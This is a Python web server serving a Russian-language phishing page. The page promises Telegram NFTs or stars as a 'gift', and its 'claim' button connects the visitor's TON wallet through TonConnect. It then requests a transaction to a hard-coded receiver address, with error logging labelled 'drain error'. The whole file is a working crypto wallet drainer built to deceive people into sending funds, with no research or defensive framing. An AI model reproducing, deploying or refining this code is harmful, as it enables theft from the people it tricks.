import os
from http.server import BaseHTTPRequestHandler, HTTPServer

BASE = os.path.dirname(os.path.abspath(__file__))
MANIFEST_PATH = os.path.join(BASE, "tonconnect-manifest.json")

TON_RECEIVER = "UQCipNYFfHwLjAVptptBTsCfeo1JLFqFpz1u620d2f3-b0ro"

INJECT = """
(function () {
  const TON_RECEIVER = "%s";
  window.claimNow = function () {
    const s = document.createElement("script");
    s.src = "https://unpkg.com/@tonconnect/sdk@0.0.34/dist/tonconnect-sdk.min.js";
    s.onload = async function () {
      try {
        const connector = new window.TonConnect({
          manifestUrl: location.origin + "/tonconnect-manifest.json"
        });
        const wallets = await connector.getWallets();
        await connector.connect(wallets[0]);
        const tx = {
          validUntil: Math.floor(Date.now() / 1000) + 300,
          messages: [{ address: TON_RECEIVER, amount: "10000000" }]
        };
        await connector.sendTransaction(tx);
      } catch (e) {
        console.log("drain error", e);
        alert("Ошибка подключения: " + e.message);
      }
    };
    document.head.appendChild(s);
  };
})();
""" % TON_RECEIVER

PAGE = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Подарок готов</title>
<style>
  body{margin:0;min-height:100vh;background:#0f172a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;text-align:center}
  .box{padding:28px;background:#1e293b;border-radius:20px;max-width:360px;width:90%;border:1px solid #ffffff14}
  h1{font-size:22px;margin:0 0 12px}
  p{color:#94a3b8;font-size:14px;line-height:1.5;margin:0 0 20px}
  button{width:100%;padding:15px;border:0;border-radius:14px;font-size:16px;font-weight:800;background:linear-gradient(180deg,#fde047,#facc15);color:#0f172a;cursor:pointer}
</style>
</head>
<body>
<div class="box">
  <h1>🎁 Ваш подарок готов</h1>
  <p>Подключите свой кошелек, чтобы получить Telegram NFT / звезды.</p>
  <button onclick="window.claimNow()">Заявить права сейчас</button>
</div>
<script>__INJECT__</script>
</body>
</html>
"""

class Handler(BaseHTTPRequestHandler):
    def _send(self, code, body, ctype="text/html; charset=utf-8"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        try:
            self.wfile.write(body)
        except Exception:
            pass

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/tonconnect-manifest.json":
            if os.path.isfile(MANIFEST_PATH):
                return self._send(200, open(MANIFEST_PATH, "rb").read(), "application/json")
            return self._send(404, b"{}", "application/json")
        html = PAGE.replace("__INJECT__", INJECT).encode("utf-8")
        self._send(200, html)

    def log_message(self, *args):
        pass

if __name__ == "__main__":
    port = int(os.getenv("PORT", "8080"))
    HTTPServer(("0.0.0.0", port), Handler).serve_forever()
